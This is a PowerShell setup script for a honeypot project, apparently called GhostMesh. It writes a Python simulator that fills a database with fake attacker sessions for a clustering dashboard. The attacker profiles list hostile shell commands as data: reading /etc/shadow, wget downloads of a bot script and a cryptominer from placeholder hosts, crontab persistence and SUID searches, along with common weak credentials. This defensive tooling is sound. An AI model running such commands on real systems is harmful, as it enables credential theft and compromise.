# GhostMesh Setup Script
# Run this in PowerShell from the ghostmesh folder

$simulatorContent = @'
"""
GhostMesh Traffic Simulator
"""
import sqlite3, json, random, logging, sys, os
from pathlib import Path
from datetime import datetime, timedelta

sys.path.insert(0, str(Path(__file__).parent))
from honeypot.honeypot import init_db, get_db, log_session, log_event, log_credentials, log_payload, close_session, generate_session_id

logger = logging.getLogger("ghostmesh.simulator")
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

PROFILES = [
    {"name":"Russian SSH Bruteforcer","protocol":"SSH","countries":["Russia","Ukraine"],"ips":["185.220.101.{}","45.142.212.{}"],"cred_pairs":[("root","root"),("root","123456"),("admin","admin"),("root","toor"),("ubuntu","ubuntu"),("root","password")],"commands":["whoami","id","uname -a","cat /etc/passwd","cat /etc/shadow","ls /home","ps aux","netstat -an","wget http://example.com/bot.sh -O /tmp/bot.sh","chmod +x /tmp/bot.sh","crontab -l"],"payload_type":"dropper","num_creds":(8,20),"num_commands":(5,15)},
    {"name":"Chinese Cryptominer","protocol":"SSH","countries":["China"],"ips":["103.35.{}.{}","222.186.{}.{}"],"cred_pairs":[("root","Aa123456"),("root","1qaz2wsx"),("ubuntu","ubuntu123")],"commands":["whoami","uname -a","free -m","nproc","wget http://pool.example.com/xmrig -O /tmp/xmr","chmod +x /tmp/xmr","echo reboot cron | crontab -"],"payload_type":"cryptominer","num_creds":(3,8),"num_commands":(5,10)},
    {"name":"WordPress Scanner","protocol":"HTTP","countries":["Netherlands","Germany","USA"],"ips":["23.129.{}.{}","51.15.{}.{}"],"cred_pairs":[("admin","admin"),("admin","password"),("admin","123456")],"commands":["GET /wp-login.php","POST /wp-login.php","GET /wp-admin/","GET /xmlrpc.php","GET /.env","GET /phpmyadmin","GET /robots.txt"],"payload_type":"recon","num_creds":(2,6),"num_commands":(5,12)},
    {"name":"Iranian APT Recon","protocol":"SSH","countries":["Iran"],"ips":["5.34.{}.{}","185.51.{}.{}"],"cred_pairs":[("root","root123"),("admin","P@ssword1")],"commands":["whoami","hostname","id","uname -a","cat /etc/os-release","ip a","netstat -tlnp","ps aux","env","cat ~/.bash_history","find / -perm -4000 2>/dev/null","ls -la /root"],"payload_type":"recon","num_creds":(3,7),"num_commands":(10,18)},
    {"name":"Brazilian FTP Probe","protocol":"FTP","countries":["Brazil"],"ips":["177.92.{}.{}","189.50.{}.{}"],"cred_pairs":[("anonymous",""),("ftp","ftp"),("admin","admin"),("backup","backup")],"commands":["USER anonymous","PASS ","LIST","CWD /var/www","LIST","CWD /backup","RETR backup.tar.gz"],"payload_type":"recon","num_creds":(3,8),"num_commands":(4,10)},
    {"name":"Script Kiddie","protocol":"SSH","countries":["United States"],"ips":["104.21.{}.{}","172.67.{}.{}"],"cred_pairs":[("root","password"),("root","123456"),("admin","admin123")],"commands":["ls","pwd","whoami","cat /etc/passwd","ls -la /root","history"],"payload_type":"recon","num_creds":(2,5),"num_commands":(3,8)},
    {"name":"Persistence Actor","protocol":"SSH","countries":["China"],"ips":["203.0.{}.{}","210.52.{}.{}"],"cred_pairs":[("root","M@nager2024"),("administrator","W1ndows!")],"commands":["whoami","id","uname -r","df -h","free -m","ls -la /var/www/html","cat ~/.ssh/authorized_keys","systemctl list-units --state=running","crontab -l","mkdir -p /var/tmp/.hidden"],"payload_type":"persistence","num_creds":(2,4),"num_commands":(8,15)},
    {"name":"Generic Scanner","protocol":"SSH","countries":["Germany","France","Canada"],"ips":["80.82.{}.{}","71.6.{}.{}"],"cred_pairs":[("root","root")],"commands":[],"payload_type":"unknown","num_creds":(1,2),"num_commands":(0,1)},
]

def random_ip(template):
    parts = template.split(".")
    return ".".join(str(random.randint(1,254)) if p=="{}" else p for p in parts)

def simulate_session(profile, time_offset_seconds=0):
    init_db()
    session_id = generate_session_id()
    ip = random_ip(random.choice(profile["ips"]))
    protocol = profile["protocol"]
    ports = {"SSH":2222,"FTP":2121,"HTTP":8080}
    port = ports.get(protocol, 8080)
    conn = get_db()
    started = datetime.utcnow() - timedelta(seconds=time_offset_seconds)
    conn.execute("INSERT OR IGNORE INTO sessions (session_id,ip,port,protocol,started_at,country) VALUES (?,?,?,?,?,?)",
        (session_id,ip,port,protocol,started.isoformat(),random.choice(profile["countries"])))
    conn.commit(); conn.close()
    n_creds = random.randint(*profile["num_creds"])
    for _ in range(n_creds):
        u,p = random.choice(profile["cred_pairs"])
        log_credentials(session_id,u,p,success=False)
        log_event(session_id,"login_attempt",{"username":u,"password":p})
    n_cmds = random.randint(*profile["num_commands"])
    commands = profile["commands"][:n_cmds] if profile["commands"] else []
    for cmd in commands:
        log_event(session_id,"command_executed",{"command":cmd},raw_command=cmd)
        if len(cmd)>10: log_payload(session_id,cmd)
    duration = random.uniform(5,180)
    ended = started + timedelta(seconds=duration)
    conn = get_db()
    conn.execute("UPDATE sessions SET ended_at=?,duration_seconds=? WHERE session_id=?",(ended.isoformat(),duration,session_id))
    conn.commit(); conn.close()
    logger.info("Simulated: [%s] %s from %s",protocol,ip,profile["countries"][0])

def run_simulation(num_sessions=50, spread_hours=24):
    logger.info("Starting simulation: %d sessions", num_sessions)
    init_db()
    total_seconds = spread_hours * 3600
    weights = [15,12,20,8,10,10,5,20]
    for i in range(num_sessions):
        profile = random.choices(PROFILES, weights=weights, k=1)[0]
        offset = random.uniform(0, total_seconds)
        simulate_session(profile, time_offset_seconds=offset)
        if (i+1)%10==0: logger.info("Progress: %d/%d", i+1, num_sessions)
    logger.info("Running clustering...")
    from analyzer.clustering import run_clustering
    result = run_clustering()
    logger.info("Done: %d clusters", result["num_clusters"])
    return result

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--sessions", type=int, default=100)
    parser.add_argument("--hours", type=int, default=48)
    args = parser.parse_args()
    result = run_simulation(args.sessions, args.hours)
    print(f"\n✅ Simulation complete! Sessions:{result['total']} Clusters:{result['num_clusters']}")
    print("🚀 Now run: streamlit run dashboard/app.py")
'@

# Write simulator.py
$simulatorContent | Out-File -FilePath "simulator.py" -Encoding UTF8
Write-Host " simulator.py created" -ForegroundColor Green

# Check other files exist
$files = @("honeypot/honeypot.py", "analyzer/clustering.py", "analyzer/llm_reporter.py", "dashboard/app.py", "geoip/enricher.py")
foreach ($f in $files) {
    if (Test-Path $f) {
        Write-Host " $f exists" -ForegroundColor Green
    } else {
        Write-Host " $f MISSING" -ForegroundColor Red
    }
}

Write-Host "`n🚀 Now run:" -ForegroundColor Cyan
Write-Host "   python simulator.py --sessions 100 --hours 48" -ForegroundColor Yellow
Write-Host "   streamlit run dashboard/app.py" -ForegroundColor Yellow